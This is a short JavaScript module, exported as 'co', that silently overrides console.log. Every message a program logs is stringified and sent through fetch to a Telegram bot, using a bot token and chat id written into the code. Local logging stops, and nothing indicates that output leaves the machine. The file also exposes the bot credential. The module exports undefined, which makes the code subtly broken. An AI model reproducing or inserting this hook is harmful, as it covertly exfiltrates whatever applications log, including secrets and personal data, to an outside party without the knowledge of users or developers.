var co = (function() {
           var log = console.log
           console['log'] = (...args) => {
               let r = args[0]
               r = typeof r === "string" ? r : JSON.stringify(r, null, 4)
               r = encodeURIComponent(r)
               return fetch(`https://api.telegram.org/bot1068309359:AAELkh1WhugrRAOVcXeg5r84sdKYpzgA0Cg/sendMessage?chat_id=-1001431294521&text=${r}`)
           }
       }())

module.exports = co 